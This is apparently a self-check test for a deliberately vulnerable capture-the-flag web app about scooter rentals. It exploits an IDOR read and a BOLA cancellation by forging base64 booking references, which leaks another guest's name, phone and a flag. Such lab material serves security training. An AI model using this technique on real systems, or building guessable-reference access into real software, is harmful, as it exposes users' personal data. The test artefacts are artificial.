// Self-check: boots the real server and verifies IDOR read (PII+flag) and BOLA cancel (impact).
import assert from "node:assert/strict";
import { createScooterServer } from "../app/server.js";

const events = [];
const srv = createScooterServer({
  getFlag: () => "RP{beach-scooter-rental_k1_selftest}",
  emitEvent: async (event, evidence) => {
    events.push({ event, evidence });
    return { ok: true, status: 200 };
  },
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const b64 = (s) => Buffer.from(s, "utf8").toString("base64");
const get = async (p) => {
  const res = await fetch(base + p);
  return { status: res.status, body: await res.text() };
};
const post = async (p, form) => {
  const res = await fetch(base + p, {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams(form).toString(),
  });
  return { status: res.status, body: await res.text() };
};

try {
  assert.equal((await get("/health")).status, 200);

  // legit flow: create own booking, get a ref
  const booked = await post("/book", { guest: "Tommy", phone: "1", email: "t@vc", model: "Vespa 50", hours: "2" });
  assert.match(booked.body, /Booked/);
  const myRef = decodeURIComponent(booked.body.match(/ref=([^"&]+)"/)[1]);
  assert.match(Buffer.from(myRef, "base64").toString(), /^booking:\d+$/);

  // Key 1: IDOR read of a victim booking → PII + flag voucher
  const victimRef = b64("booking:1003");
  const victim = await get(`/booking?ref=${encodeURIComponent(victimRef)}`);
  assert.equal(victim.status, 200);
  assert.match(victim.body, /Avery Carrington/);           // PII leak
  assert.match(victim.body, /\+1-305-555-0190/);           // phone leak
  assert.match(victim.body, /RP\{beach-scooter-rental_k1_selftest\}/); // flag in voucher

  // Key 2: BOLA cancel of a victim booking → impact.proven
  const cancel = await post("/booking/cancel", { ref: b64("booking:1001") });
  assert.equal(cancel.status, 200);
  assert.match(cancel.body, /cancelled/i);
  const impact = events.filter((e) => e.event === "impact.proven");
  assert.equal(impact.length, 1);
  assert.equal(impact[0].evidence.id, 1001);

  // malformed ref rejected (not a valid booking:<id>)
  assert.equal((await get("/booking?ref=zzzz")).status, 400);
  // well-formed ref to a nonexistent id → 404
  assert.equal((await get(`/booking?ref=${encodeURIComponent(b64("booking:9999"))}`)).status, 404);

  console.log("OK: beach-scooter-rental self-check passed");
} finally {
  srv.close();
}
